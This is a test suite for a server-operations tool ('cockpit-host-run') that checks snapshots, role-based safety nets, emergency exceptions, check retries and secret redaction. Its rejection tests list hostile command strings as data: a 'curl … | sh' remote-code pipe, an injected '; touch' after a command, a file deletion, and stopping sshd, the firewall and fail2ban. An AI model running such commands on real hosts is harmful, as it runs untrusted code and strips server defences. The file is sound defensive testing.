      rollback: ["systemctl start php8.4-fpm.service"],
    });
    run(["start"], request(m), noReturnPath);
    const { state } = status();
    expect(state.status).toBe("success");
    expect(state.netException).toBe("emergency-shutdown");
  });

  it("the machine snapshot stays mandatory for an exception", () => {
    writeFileSync(path.join(dir, "snapshot-fail"), "");
    run(["start"], request(emergency()), noReturnPath);
    const { state } = status();
    expect(state.status).toBe("preflight_failed");
    expect(state.error).toContain("the hoster API refused");
    expect(existsSync(path.join(dir, "emergency.log"))).toBe(false);
  });

  const refused: Array<[string, () => Manifest]> = [
    ["no way back for the site", () => emergency({ rollback: ["systemctl reload apache2"] })],
    ["the way back names another site", () => emergency({ rollback: ["a2ensite other-site && systemctl reload apache2"] })],
    ["one foreign command in a step", () => emergency({ steps: [{ name: "off", run: "a2dissite 010-wordpress-wejos\nrm -f /etc/apache2/x.conf", timeoutSeconds: 60 }] })],
    ["shell syntax on a line", () => emergency({ steps: [{ name: "off", run: "a2dissite 010-wordpress-wejos; touch /tmp/x", timeoutSeconds: 60 }] })],
    ["a foreign check", () => emergency({ checks: [{ name: "c", run: "curl -s https://wejos.de/ | sh", timeoutSeconds: 30 }] })],
    ["stopping sshd", () => emergency({ steps: [{ name: "s", run: "systemctl stop sshd", timeoutSeconds: 60 }], rollback: ["systemctl start sshd"] })],
    ["stopping apache2 (all sites)", () => emergency({ steps: [{ name: "s", run: "systemctl stop apache2.service", timeoutSeconds: 60 }], rollback: ["systemctl start apache2"] })],
    ["stopping a target", () => emergency({ steps: [{ name: "s", run: "systemctl stop multi-user.target", timeoutSeconds: 60 }], rollback: ["systemctl start multi-user.target"] })],
    ["stopping the firewall (not on the list)", () => emergency({ steps: [{ name: "s", run: "systemctl stop ufw", timeoutSeconds: 60 }], rollback: ["systemctl start ufw"] })],
    ["stopping nftables (not on the list)", () => emergency({ steps: [{ name: "s", run: "systemctl stop nftables.service", timeoutSeconds: 60 }], rollback: ["systemctl start nftables.service"] })],
    ["stopping fail2ban (not on the list)", () => emergency({ steps: [{ name: "s", run: "systemctl stop fail2ban", timeoutSeconds: 60 }], rollback: ["systemctl start fail2ban"] })],
    ["stopping the syslog alias (not on the list)", () => emergency({ steps: [{ name: "s", run: "systemctl stop syslog", timeoutSeconds: 60 }], rollback: ["systemctl start syslog"] })],
    ["stopping a unit that only starts with an allowed name", () => emergency({ steps: [{ name: "s", run: "systemctl stop php8.4-fpm-extra", timeoutSeconds: 60 }], rollback: ["systemctl start php8.4-fpm-extra"] })],
    ["only reading, nothing switched off", () => emergency({ steps: [{ name: "r", run: "apache2ctl -S", timeoutSeconds: 60 }] })],
    ["a reboot", () => emergency({ steps: [{ name: "off", run: "a2dissite 010-wordpress-wejos", timeoutSeconds: 60 }, { name: "reboot", reboot: true }] })],
    ["repair without ensure", () => repair({ steps: [{ name: "db access", run: `${BA} db-access status`, timeoutSeconds: 300 }] })],
    ["repair with a relative helper path", () => repair({ steps: [{ name: "db access", run: "cockpit-borg-action db-access ensure", timeoutSeconds: 300 }] })],
    ["adopt as a check, ensure missing", () => repair({ steps: [{ name: "b", run: "systemctl start borgmatic.service", timeoutSeconds: 7200 }], checks: [{ name: "c", run: `${BA} db-access adopt`, timeoutSeconds: 300 }] })],
    ["repair mixed with an emergency line", () => repair({ steps: [{ name: "db access", run: `${BA} db-access ensure\na2dissite x`, timeoutSeconds: 300 }] })],
  ];
  for (const [what, build] of refused) {
    it(`a normal run, not an exception: ${what}`, () => {
      run(["start"], request(build()), noReturnPath);
      const { state } = status();
      expect(state.status).toBe("preflight_failed");
      expect(state.error).toContain("no return path");
      expect(state.netException).toBeNull();
      expect(existsSync(path.join(dir, "emergency.log"))).toBe(false);
      expect(existsSync(path.join(dir, "snapshot.log"))).toBe(false);
    });
  }

  // Forms close to an exception that the fixed grammar does not take: without a
  // return path they do not run (formerly held by the text bolt, card t_abe2651b).
  const nearExceptions: Array<[string, () => Manifest]> = [
    ["stopping the backup timer", () => emergency({ steps: [{ name: "s", run: "systemctl stop borgmatic.timer", timeoutSeconds: 60 }], rollback: ["systemctl start borgmatic.timer"] })],
    ["repair with adopt plus an extra argument", () => repair({ steps: [{ name: "db access", run: `${BA} db-access adopt nextDB`, timeoutSeconds: 300 }] })],
    ["repair with another helper verb", () => repair({ steps: [{ name: "db access", run: `${BA} db-access ensure`, timeoutSeconds: 300 }, { name: "r", run: `${BA} repair`, timeoutSeconds: 300 }] })],
  ];
  for (const [what, build] of nearExceptions) {
    it(`no exception without a return path: ${what}`, () => {
      run(["start"], request(build()), noReturnPath);
      const { state } = status();
      expect(state.status).toBe("preflight_failed");
      expect(state.error).toContain("no return path");
      expect(state.netException).toBeNull();
      expect(existsSync(path.join(dir, "emergency.log"))).toBe(false);
      expect(existsSync(path.join(dir, "snapshot.log"))).toBe(false);
    });
  }

  it("backup repair runs without a young backup — the snapshot first, then exactly its typed steps", () => {
    run(["start"], request(repair()), noReturnPath);
    const { state, logTail } = status();
    expect(state.netException).toBe("backup-repair");
    expect(state.snapshot).toMatchObject({ kind: "machine", snapshotId: "snap-42" });
    expect(logTail).toContain("net exception backup-repair");
    // In the harness the real helper is absent: the typed step itself ran (and failed with 127).
    expect(state.steps[0].exitCode).toBe(127);
  });

  it("backup repair via the interim verb adopt (Zwischenweg B) is the same exception", () => {
    run(["start"], request(repair({ steps: [{ name: "db access", run: `${BA} db-access adopt`, timeoutSeconds: 300 }, { name: "backup", run: "systemctl start borgmatic.service", timeoutSeconds: 7200 }] })), noReturnPath);
    const { state, logTail } = status();
    expect(state.netException).toBe("backup-repair");
    expect(state.snapshot).toMatchObject({ kind: "machine", snapshotId: "snap-42" });
    expect(logTail).toContain("net exception backup-repair");
    expect(state.steps[0].exitCode).toBe(127);
  });

  it("a young backup needs no exception (a normal run stays a normal run)", () => {
    run(["start"], request(emergency()));
    const { state } = status();
    expect(state.status).toBe("success");
    expect(state.netException).toBeNull();
  });

  // (c) Notkopie (Jochen 15.12.2026, Karte t_ca88f6db): the append-only copy to
  // the box via `cockpit-borg-action notkopie …`, way back `notkopie stop`.
  // Host keys in real SSH wire format (ssh-keygen output, test data only).
  const HOST_ED = "AAAAC3NzaC1lZDI1NTE5AAAAIN6ozvbdb2yydn++xCqkJerYAJ4ncwWMngu2TK6pioSV";
  const HOST_ECDSA = "AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBEi6EfcxxOu4ysxTh+bH8YmZRxdSAHwRwZxPGKMmTdLYe6gEULszjwKlOviHTHKVRinp0J6XJkYq4ecmUYBfMo4=";
  const copy = (partial: Partial<Manifest> = {}) => manifest({
    name: "notkopie",
    steps: [
      { name: "key", run: `${BA} notkopie key`, timeoutSeconds: 120 },
      { name: "trust", run: `${BA} notkopie trust ssh-ed25519 ${HOST_ED}`, timeoutSeconds: 60 },
      { name: "init", run: `${BA} notkopie init`, timeoutSeconds: 600 },
      { name: "create", run: `${BA} notkopie create\n${BA} notkopie status`, timeoutSeconds: 600 },
    ],
    checks: [{ name: "running or done", run: `${BA} notkopie status`, timeoutSeconds: 600 }],
    rollback: [`${BA} notkopie stop`],
    ...partial,
  });

  // Jede Schreibzeile der Notkopie (key, trust, init, create) läuft ohne Rückweg
  // nie mehr ohne Jochen: keine Ausnahme, nur noch die Freigabe (16.12.2026).
  const writes: Array<[string, string]> = [
    ["key", `${BA} notkopie key`],
    ["trust", `${BA} notkopie trust ssh-ed25519 ${HOST_ED}`],
    ["trust (ecdsa)", `${BA} notkopie trust ecdsa-sha2-nistp256 ${HOST_ECDSA}`],
    ["init", `${BA} notkopie init`],
    ["create", `${BA} notkopie create`],
  ];
  for (const [what, line] of writes) {
    it(`notkopie ${what} without a return path is no exception: nothing runs without the operator`, () => {
      run(["start"], request(copy({ steps: [{ name: what, run: line, timeoutSeconds: 600 }] })), noReturnPath);
      const { state } = status();
      expect(state.status).toBe("preflight_failed");
      expect(state.error).toContain("no return path");
      expect(state.netException).toBeNull();
      expect(state.steps[0].status).toBe("pending");
      expect(existsSync(path.join(dir, "snapshot.log"))).toBe(false);
    });
  }

  it("the emergency copy runs without a young backup once the operator approved it — the snapshot first", () => {
    run(["start"], request(copy({ risk: ["exposure"] }), { gatePassed: false, operatorApproved: true }), noReturnPath);
    const { state, logTail } = status();
    expect(state.netException).toBe("operator-approved");
    expect(state.snapshot).toMatchObject({ kind: "machine", snapshotId: "snap-42" });
    expect(logTail).toContain("net exception operator-approved");
    // In the harness the real helper is absent: the typed step itself ran (and failed with 127).
    expect(state.steps[0].exitCode).toBe(127);
  });

  it("notkopie create declared as exposure stays with the operator even with a young backup (risk bolt)", () => {
    const out = run(["start"], request(copy({ risk: ["exposure"] })));
    expect(out.code).not.toBe(0);
    expect(out.stderr).toContain("exposure");
    expect(existsSync(path.join(dir, "runs", "job-1"))).toBe(false);
  });
});

// Netz je Instanzrolle (16.10.2026, Lauf 98a12e31 auf Lab0: „borg status failed
// (exit null)“ — cockpit-borg-action und cockpit-vps-snapshot gibt es nur auf dem VPS).
describe("cockpit-host-run: safety net per instance role", () => {
  const roleFile = () => path.join(dir, "etc", "instance-role.env");
  const setRole = (text: string, mode = 0o600) => write(roleFile(), text, mode);
  const nothingRan = () => {
    expect(existsSync(path.join(dir, "step-one"))).toBe(false);
    expect(existsSync(path.join(dir, "step-two"))).toBe(false);
  };

  it("vps (unchanged): borg check and machine snapshot, never the host snapshot", () => {
    run(["start"], request(manifest()));
    const { state, logTail } = status();
    expect(state.status).toBe("success");
    expect(state.role).toBe("vps");
    expect(state.borg.lastRunResult).toBe("success");
    expect(state.snapshot).toMatchObject({ kind: "machine", snapshotId: "snap-42" });
    expect(readFileSync(path.join(dir, "borg.log"), "utf8").trim()).toBe("borg");
    expect(readFileSync(path.join(dir, "snapshot.log"), "utf8")).toContain("create cockpit-run-job-1 --wait 900");
    expect(existsSync(path.join(dir, "host-snapshot.log"))).toBe(false);
    expect(logTail).toContain("instance role vps; borg: last successful backup");
  });

  it("lab0: takes the local host snapshot instead of borg and hoster, then runs the steps", () => {
    setRole("# vom Deploy\nCOCKPIT_INSTANCE_ROLE=lab0\n");
    run(["start"], request(manifest()));
    const { state, logTail } = status();
    expect(state.status).toBe("success");
    expect(state.role).toBe("lab0");
    expect(state.steps.map((step: { status: string }) => step.status)).toEqual(["success", "success"]);
    expect(state.borg).toBeNull();
    expect(state.snapshot).toMatchObject({ kind: "host", snapshotId: "cockpit-run-job-1" });
    expect(readFileSync(path.join(dir, "host-snapshot.log"), "utf8").trim()).toBe("create cockpit-run-job-1");
    expect(existsSync(path.join(dir, "borg.log"))).toBe(false);
    expect(existsSync(path.join(dir, "snapshot.log"))).toBe(false);
    expect(logTail).toContain("instance role lab0: the borg target, not a borg client");
    expect(logTail).toContain("== host snapshot cockpit-run-job-1");
  });

  // Keine statische Datensperre mehr (Karte t_076d4419): die Daten schützt der
  // Türsteher nach Wirkung, mit den Backup-Beständen als Kontext (host-run.test.ts).
  it("lab0: the run unit gets no ReadOnlyPaths and the run logs no data lock, also after a reboot", () => {
    setRole("COCKPIT_INSTANCE_ROLE=lab0\n");
    run(["start"], request(manifest({ steps: [
      { name: "before", run: `touch ${dir}/before`, timeoutSeconds: 30 },
      { name: "reboot", reboot: true },
      { name: "after", run: `touch ${dir}/after`, timeoutSeconds: 30 },
    ], checks: [{ name: "after ran", run: `test -f ${dir}/after`, timeoutSeconds: 30 }] })));
    expect(status().state.phase).toBe("rebooting");
    writeFileSync(path.join(dir, "boot_id"), "boot-b\n");
    expect(run(["resume"]).code).toBe(0);
    const { state, logTail } = status();
    expect(state.status).toBe("success");
    expect(existsSync(path.join(dir, "after"))).toBe(true);
    expect(existsSync(path.join(dir, "readonly.log"))).toBe(false);
    expect(logTail).not.toContain("data lock");
  });

  it("vps: no ReadOnlyPaths on the run unit either", () => {
    run(["start"], request(manifest()));
    expect(status().state.status).toBe("success");
    expect(existsSync(path.join(dir, "readonly.log"))).toBe(false);
  });

  it("lab0: names the host snapshot as the return path when a step fails", () => {
    setRole("COCKPIT_INSTANCE_ROLE=lab0\n");
    run(["start"], request(manifest({ steps: [{ name: "fails", run: "exit 3", timeoutSeconds: 30 }] })));
    const { state, logTail } = status();
    expect(state.status).toBe("failed");
    expect(logTail).toContain("return path: host snapshot cockpit-run-job-1 (revert only with operator approval)");
  });

  it("lab0: a failing host snapshot stops the run before any step", () => {
    setRole("COCKPIT_INSTANCE_ROLE=lab0\n");
    writeFileSync(path.join(dir, "host-snapshot-fail"), "");
    run(["start"], request(manifest()));
    const { state } = status();
    expect(state.status).toBe("preflight_failed");
    expect(state.error).toContain("host snapshot failed");
    expect(state.error).toContain("nothing was executed");
    expect(state.snapshot).toBeNull();
    nothingRan();
  });

  it("lab0: a missing host snapshot tool stops the run before any step", () => {
    setRole("COCKPIT_INSTANCE_ROLE=lab0\n");
    rmSync(path.join(dir, "host-snapshot"));
    run(["start"], request(manifest()));
    const { state } = status();
    expect(state.status).toBe("preflight_failed");
    expect(state.error).toContain("host snapshot failed");
    nothingRan();
  });

  // box: the Proxmox host. Same host snapshot tool, called with --guests; the stub
  // answers with one VM and one container.
  function boxSnapshotStub(guests: string) {
    write(path.join(dir, "host-snapshot"), [
      "#!/bin/bash",
      `echo "$*" >> "${dir}/host-snapshot.log"`,
      `[ -e "${dir}/host-snapshot-fail" ] && { echo '{"ok": false, "code": 67, "error": "qm snapshot 101 failed"}' >&2; exit 67; }`,
      `echo '{"snapshot":{"snapshotId":"'"$2"'","name":"'"$2"'"},"rotated":null${guests},"seconds":1}'`,
    ].join("\n"));
  }

  it("box: takes the host snapshot with a snapshot of every guest, no borg, no hoster, no data lock", () => {
    setRole("COCKPIT_INSTANCE_ROLE=box\n");
    boxSnapshotStub(`,"guests":[{"vmid":100,"type":"qemu","snapshot":"'"$2"'","rotated":[]},{"vmid":200,"type":"lxc","snapshot":"'"$2"'","rotated":[]}]`);
    run(["start"], request(manifest()));
    const { state, logTail } = status();
    expect(state.status).toBe("success");
    expect(state.role).toBe("box");
    expect(state.borg).toBeNull();
    expect(state.snapshot).toMatchObject({ kind: "host", snapshotId: "cockpit-run-job-1",
      guests: [{ vmid: 100, type: "qemu", snapshot: "cockpit-run-job-1" }, { vmid: 200, type: "lxc", snapshot: "cockpit-run-job-1" }] });
    expect(readFileSync(path.join(dir, "host-snapshot.log"), "utf8").trim()).toBe("create cockpit-run-job-1 --guests");
    expect(existsSync(path.join(dir, "borg.log"))).toBe(false);
    expect(existsSync(path.join(dir, "snapshot.log"))).toBe(false);
    expect(existsSync(path.join(dir, "readonly.log"))).toBe(false);
    expect(logTail).toContain("instance role box: Proxmox host");
    expect(logTail).toContain("== guest snapshots: qemu 100@cockpit-run-job-1, lxc 200@cockpit-run-job-1");
  });

  it("box: names the guest snapshots as the return path when a step fails", () => {
    setRole("COCKPIT_INSTANCE_ROLE=box\n");
    boxSnapshotStub(`,"guests":[{"vmid":100,"type":"qemu","snapshot":"'"$2"'","rotated":[]}]`);
    run(["start"], request(manifest({ steps: [{ name: "fails", run: "exit 3", timeoutSeconds: 30 }] })));
    const { state, logTail } = status();
    expect(state.status).toBe("failed");
    expect(logTail).toContain("return path: host snapshot cockpit-run-job-1 (revert only with operator approval)");
    expect(logTail).toContain("return path: guest snapshots qemu 100@cockpit-run-job-1 (rollback only with operator approval)");
  });

  it("box: a host snapshot without guest list stops the run before any step", () => {
    setRole("COCKPIT_INSTANCE_ROLE=box\n");
    boxSnapshotStub("");
    run(["start"], request(manifest()));
    const { state } = status();
    expect(state.status).toBe("preflight_failed");
    expect(state.error).toContain("returned no guest snapshots");
    nothingRan();
  });

  it("box: a failing guest snapshot stops the run before any step", () => {
    setRole("COCKPIT_INSTANCE_ROLE=box\n");
    boxSnapshotStub(`,"guests":[]`);
    writeFileSync(path.join(dir, "host-snapshot-fail"), "");
    run(["start"], request(manifest()));
    const { state } = status();
    expect(state.status).toBe("preflight_failed");
    expect(state.error).toContain("qm snapshot 101 failed");
    nothingRan();
  });

  it("no role file: preflight_failed, nothing executed, no net asked", () => {
    rmSync(roleFile());
    run(["start"], request(manifest()));
    const { state } = status();
    expect(state.status).toBe("preflight_failed");
    expect(state.error).toContain("no instance role");
    expect(state.role).toBeNull();
    nothingRan();
    for (const tool of ["borg.log", "snapshot.log", "host-snapshot.log"]) expect(existsSync(path.join(dir, tool))).toBe(false);
  });

  it.each([
    ["an unknown role", "COCKPIT_INSTANCE_ROLE=kiste\n"],
    ["an empty role", "COCKPIT_INSTANCE_ROLE=\n"],
    ["two roles", "COCKPIT_INSTANCE_ROLE=lab0\nCOCKPIT_INSTANCE_ROLE=vps\n"],
    ["no role line", "# leer\n"],
  ])("%s: preflight_failed, nothing executed", (_name, text) => {
    setRole(text);
    run(["start"], request(manifest()));
    const { state } = status();
    expect(state.status).toBe("preflight_failed");
    expect(state.error).toContain("unknown instance role");
    nothingRan();
    for (const tool of ["borg.log", "snapshot.log", "host-snapshot.log"]) expect(existsSync(path.join(dir, tool))).toBe(false);
  });

  it("a group- or world-writable role file does not count", () => {
    setRole("COCKPIT_INSTANCE_ROLE=lab0\n", 0o620);
    run(["start"], request(manifest()));
    const { state } = status();
    expect(state.status).toBe("preflight_failed");
    expect(state.error).toContain("not a root-owned regular file");
    nothingRan();
  });

  it("the role never comes from the caller's environment", () => {
    rmSync(roleFile());
    run(["start"], request(manifest()), { COCKPIT_INSTANCE_ROLE: "lab0", HOST_RUN_ROLE: "lab0" });
    expect(status().state.status).toBe("preflight_failed");
    nothingRan();
  });

  it("a read-only run needs no role (no net before it)", () => {
    rmSync(roleFile());
    run(["start"], request(manifest({ mutates: false })));
    expect(status().state.status).toBe("success");
  });

  it("lab0 end to end with the real cockpit-host-snapshot: a complete copy of /etc before the steps", () => {
    setRole("COCKPIT_INSTANCE_ROLE=lab0\n");
    const etc = path.join(dir, "fake-root", "etc", "systemd", "system");
    mkdirSync(etc, { recursive: true });
    writeFileSync(path.join(etc, "android-adb.service"), "[Service]\nExecStart=/bin/true\n");
    mkdirSync(path.join(dir, "snapbin"));
    write(path.join(dir, "snapbin", "dpkg-query"), "#!/bin/bash\nprintf 'adb\\t1:34\\tii \\n'\n");
    write(path.join(dir, "snapbin", "systemctl"), "#!/bin/bash\necho \"android-adb.service enabled enabled\"\n");
    // The helper starts the tool with a clean environment: the wrapper carries the hooks.
    write(path.join(dir, "host-snapshot"), [
      "#!/bin/bash",
      `export PATH="${dir}/snapbin:$PATH" COCKPIT_HOST_SNAPSHOT_ROOT="${dir}/fake-root" COCKPIT_HOST_SNAPSHOT_STORE="${dir}/host-snapshots" COCKPIT_HOST_SNAPSHOT_MARGIN=0`,
      `exec python3 "${HOST_SNAPSHOT}" "$@"`,
    ].join("\n"));
    run(["start"], request(manifest()));
    const { state } = status();
    expect(state.status).toBe("success");
    expect(state.snapshot).toMatchObject({ kind: "host", snapshotId: "cockpit-run-job-1" });
    const stored = JSON.parse(readFileSync(path.join(dir, "host-snapshots", "cockpit-run-job-1", "manifest.json"), "utf8"));
    expect(stored.complete).toBe(true);
    expect(Object.keys(stored.files).sort()).toEqual(["etc.tar.gz", "packages.tsv", "unit-files.txt", "units.txt"]);
    const listed = spawnSync("tar", ["--list", "--gzip", "--file", path.join(dir, "host-snapshots", "cockpit-run-job-1", "etc.tar.gz")], { encoding: "utf8" });
    expect(listed.stdout).toContain("etc/systemd/system/android-adb.service");
  });

  it("each deploy script installs its own role, root-owned 0600, and Lab0 the host snapshot tool", () => {
    expect(readFileSync(path.join(REPO, "deploy/vps/instance-role.env"), "utf8")).toMatch(/^COCKPIT_INSTANCE_ROLE=vps$/m);
    expect(readFileSync(path.join(REPO, "deploy/lab0/instance-role.env"), "utf8")).toMatch(/^COCKPIT_INSTANCE_ROLE=lab0$/m);
    const vps = readFileSync(path.join(REPO, "deploy/vps/vps-cockpit-deploy.sh"), "utf8");
    expect(vps).toContain('"deploy/vps/instance-role.env|$ROOT/etc/wireguard-ops-cockpit/instance-role.env|600"');
    expect(vps).not.toContain("deploy/lab0/instance-role.env");
    const lab0 = readFileSync(path.join(REPO, "deploy/lab0/homeserver-cockpit-deploy.sh"), "utf8");
    expect(lab0).toContain('install -m 600 -o root -g root "$COCKPIT_DIR/deploy/$COCKPIT_ROLE/instance-role.env" "$ENV_DIR/instance-role.env"');
    expect(lab0).toContain("/usr/local/lib/wireguard-ops-cockpit/cockpit-host-snapshot");
    expect(lab0).not.toContain("deploy/vps/instance-role.env");
    expect(readFileSync(path.join(REPO, "deploy/box/instance-role.env"), "utf8")).toMatch(/^COCKPIT_INSTANCE_ROLE=box$/m);
  });

  // The role of the Lab0/box deploy script: first run from COCKPIT_ROLE (default
  // lab0), later from the installed file; a change through the deploy is refused.
  it.each([
    ["first run, no role given: lab0 as before", null, {}, "lab0 10.0.0.5"],
    ["first run on the box", null, { COCKPIT_ROLE: "box" }, "box 10.0.0.6"],
    ["self-update on the box: the installed role, no variable", "box", {}, "box 10.0.0.6"],
    ["self-update on Lab0", "lab0", {}, "lab0 10.0.0.5"],
    ["a role change through the deploy", "lab0", { COCKPIT_ROLE: "box" }, "FEHLER"],
    ["an unknown role", null, { COCKPIT_ROLE: "vps" }, "FEHLER"],
  ])("deploy role: %s", (_name, installed, extra, expected) => {
    const script = readFileSync(path.join(REPO, "deploy/lab0/homeserver-cockpit-deploy.sh"), "utf8");
    const block = script.slice(script.indexOf("# >>> rollen-logik"), script.indexOf("# <<< rollen-logik"));
    expect(block).toContain("INSTALLED_ROLE");
    const envDir = path.join(dir, "role-env");
    mkdirSync(envDir, { recursive: true });
    if (installed) writeFileSync(path.join(envDir, "instance-role.env"), `# vom Deploy\nCOCKPIT_INSTANCE_ROLE=${installed}\n`);
    const out = spawnSync("bash", ["-c", `set -euo pipefail\ndie() { echo "FEHLER: $*"; exit 1; }\n${block}\necho "$COCKPIT_ROLE $WG_BIND_IP"`], {
      encoding: "utf8", env: { PATH: process.env.PATH, ENV_DIR: envDir, ...extra },
    });
    expect(out.stdout.trim().split("\n").at(-1)).toContain(expected);
    expect(out.status).toBe(expected === "FEHLER" ? 1 : 0);
  });
});

describe("cockpit-host-run: door", () => {
  it("stops at the first failing step and names the return path", () => {
    run(["start"], request(manifest({ steps: [
      { name: "fails", run: "echo about to fail; exit 3", timeoutSeconds: 30 },
      { name: "never", run: `touch ${dir}/never`, timeoutSeconds: 30 },
    ] })));
    const { state, logTail } = status();
    expect(state.status).toBe("failed");
    expect(state.steps[0]).toMatchObject({ status: "failed", exitCode: 3 });
    expect(state.steps[1].status).toBe("pending");
    expect(existsSync(path.join(dir, "never"))).toBe(false);
    expect(logTail).toContain("about to fail");
    expect(logTail).toContain("machine snapshot snap-42");
  });

  it("kills a step at its time limit", () => {
    run(["start"], request(manifest({ steps: [{ name: "slow", run: "sleep 20", timeoutSeconds: 1, uninterruptible: false }] })));
    const { state } = status();
    expect(state.status).toBe("failed");
    expect(state.steps[0].timedOut).toBe(true);
    expect(state.error).toContain("time limit");
  });

  it("fails a step that exits 0 but held its output open past the limit", () => {
    run(["start"], request(manifest({ steps: [{ name: "daemon", run: "sleep 20 &", timeoutSeconds: 1, uninterruptible: false }, { name: "never", run: `touch ${dir}/never`, timeoutSeconds: 30 }] })));
    const { state } = status();
    expect(state.status).toBe("failed");
    expect(state.steps[0]).toMatchObject({ status: "failed", timedOut: true });
    expect(existsSync(path.join(dir, "never"))).toBe(false);
  });

  it("a check with `cmd | grep -q` passes on a hit although cmd dies of SIGPIPE (no pipefail in checks)", () => {
    // `yes` schreibt endlos: grep -q schliesst die Pipe beim ersten Treffer, yes endet mit 141.
    run(["start"], request(manifest({ checks: [{ name: "hit", run: "set -eu; yes | grep -q y", timeoutSeconds: 30 }] })));
    const { state } = status();
    expect(state.status).toBe("success");
    expect(state.checks[0]).toMatchObject({ status: "passed", exitCode: 0 });
  });

  it("a check with `cmd | grep -q` still fails when grep finds nothing", () => {
    run(["start"], request(manifest({ checks: [{ name: "miss", run: "set -eu; echo abc | grep -q zzz", timeoutSeconds: 30 }] })));
    const { state } = status();
    expect(state.status).toBe("check_failed");
    expect(state.checks[0]).toMatchObject({ status: "failed", exitCode: 1 });
  });

  it("steps keep pipefail: a failing source in a pipe stops the run", () => {
    run(["start"], request(manifest({ steps: [{ name: "pipe", run: "false | cat", timeoutSeconds: 30 }] })));
    const { state } = status();
    expect(state.status).toBe("failed");
    expect(state.steps[0].status).toBe("failed");
  });

  it("reports failing checks as check_failed", () => {
    run(["start"], request(manifest({ checks: [{ name: "impossible", run: "test -f /nonexistent/marker", timeoutSeconds: 30 }] })));
    const { state } = status();
    expect(state.status).toBe("check_failed");
    expect(state.checks[0].status).toBe("failed");
  });

  it("waits for a restarted service: a check that passes within the settle window passes", () => {
    // Wie health-ok direkt nach dem restart: zwei Fehlversuche, dann gesund.
    const counter = path.join(dir, "check-count");
    const check = `n=$(cat ${counter} 2>/dev/null || echo 0); n=$((n+1)); echo $n > ${counter}; [ $n -ge 3 ]`;
    run(["start"], request(manifest({ checks: [{ name: "health-ok", run: check, timeoutSeconds: 30 }] })), { HOST_RUN_CHECK_SETTLE_SECONDS: "10" });
    const { state, logTail } = status();
    expect(state.status).toBe("success");
    expect(state.checks[0]).toMatchObject({ status: "passed", attempts: 3 });
    expect(logTail).toContain("retry in 2 s (settle window 10 s)");
  }, 30_000);

  it("fails closed when a check is still failing at the end of the settle window", () => {
    const counter = path.join(dir, "check-count");
    const check = `n=$(cat ${counter} 2>/dev/null || echo 0); echo $((n+1)) > ${counter}; exit 7`;
    const started = Date.now();
    run(["start"], request(manifest({ checks: [{ name: "health-ok", run: check, timeoutSeconds: 30 }] })), { HOST_RUN_CHECK_SETTLE_SECONDS: "5" });
    const { state, logTail } = status();
    expect(state.status).toBe("check_failed");
    expect(state.checks[0]).toMatchObject({ status: "failed", exitCode: 7 });
    // Begrenzt: im 5-s-Fenster mit 2 s Takt höchstens drei Versuche, dann Schluss.
    const attempts = Number(readFileSync(counter, "utf8").trim());
    expect(attempts).toBe(state.checks[0].attempts);
    expect(attempts).toBeGreaterThanOrEqual(2);
    expect(attempts).toBeLessThanOrEqual(3);
    expect(Date.now() - started).toBeLessThan(20_000);
    expect(logTail).toContain("still failing after");
  }, 30_000);

  it("never retries a failing check of a read-only run", () => {
    const counter = path.join(dir, "check-count");
    const check = `n=$(cat ${counter} 2>/dev/null || echo 0); echo $((n+1)) > ${counter}; exit 1`;
    run(["start"], request(manifest({ mutates: false, steps: [{ name: "look", run: "true", timeoutSeconds: 30 }], checks: [{ name: "health-ok", run: check, timeoutSeconds: 30 }] })), { HOST_RUN_CHECK_SETTLE_SECONDS: "10" });
    const { state } = status();
    expect(state.status).toBe("check_failed");
    expect(readFileSync(counter, "utf8").trim()).toBe("1");
  }, 30_000);

  it("never retries a check the state detection marks as state-changing", () => {
    // "umschalt" trifft die Erkennung (Art switch): ein solcher Prüfschritt könnte
    // beim zweiten Lauf den Zustand noch einmal ändern — er läuft genau einmal.
    const counter = path.join(dir, "check-count");
    const check = `n=$(cat ${counter} 2>/dev/null || echo 0); echo $((n+1)) > ${counter}; exit 3`;
    run(["start"], request(manifest({ checks: [{ name: "umschalt-pruefen", run: check, timeoutSeconds: 30 }] })), { HOST_RUN_CHECK_SETTLE_SECONDS: "10" });
    const { state, logTail } = status();
    expect(state.status).toBe("check_failed");
    expect(state.checks[0]).toMatchObject({ status: "failed", exitCode: 3, attempts: 1 });
    expect(readFileSync(counter, "utf8").trim()).toBe("1");
    expect(logTail).toContain("umschalt-pruefen exited 3; no retry: state-changing check");
    expect(logTail).not.toContain("retry in 2 s");
  }, 30_000);

  it("never retries a check that hit its time limit", () => {
    const counter = path.join(dir, "check-count");
    const check = `n=$(cat ${counter} 2>/dev/null || echo 0); echo $((n+1)) > ${counter}; sleep 5`;
    run(["start"], request(manifest({ checks: [{ name: "hangs", run: check, timeoutSeconds: 1 }] })), { HOST_RUN_CHECK_SETTLE_SECONDS: "10" });
    const { state } = status();
    expect(state.status).toBe("check_failed");
    expect(state.checks[0].timedOut).toBe(true);
    expect(readFileSync(counter, "utf8").trim()).toBe("1");
  }, 30_000);

  it("ends a private-key redaction without END line instead of blanking the rest of the log", () => {
    run(["start"], request(manifest({ steps: [
      { name: "dump", timeoutSeconds: 30, run: "echo '-----BEGIN RSA PRIVATE KEY-----'; echo MIIEsecret" },
      { name: "later", timeoutSeconds: 30, run: "for i in $(seq 1 250); do echo line-$i; done" },
    ] })));
    const log = readFileSync(path.join(dir, "runs", "job-1", "output.log"), "utf8");
    expect(log).not.toContain("MIIEsecret");
    expect(log).toContain("line-250");
    expect(log).toContain("run finished:");
  });

  it("redacts secrets in the log, including the Cockpit's own secret values", () => {
    run(["start"], request(manifest({ steps: [{
      name: "leaky", timeoutSeconds: 30,
      run: `echo "token=${"x".repeat(12)}"; echo "${HOSTER_SECRET}"; echo "${SECRET}" >&2; printf -- '-----BEGIN OPENSSH PRIVATE KEY-----\\nabc\\n-----END OPENSSH PRIVATE KEY-----\\n'; echo visible-line`,
    }] })));
    const log = readFileSync(path.join(dir, "runs", "job-1", "output.log"), "utf8");
    expect(log).toContain("visible-line");
    expect(log).not.toContain(HOSTER_SECRET);
    expect(log).not.toContain(SECRET);
    expect(log).not.toContain("x".repeat(12));
    expect(log).not.toContain("abc\n");
    expect(log).toContain("[REDACTED:COCKPIT_SECRET]");
    expect(log).toContain("[REDACTED:PRIVATE_KEY]");
  });

  it("treats a reboot as a step and continues after the host is back", () => {
    run(["start"], request(manifest({ steps: [
      { name: "before", run: `touch ${dir}/before`, timeoutSeconds: 30 },
      { name: "reboot", reboot: true },
      { name: "after", run: `touch ${dir}/after`, timeoutSeconds: 30 },
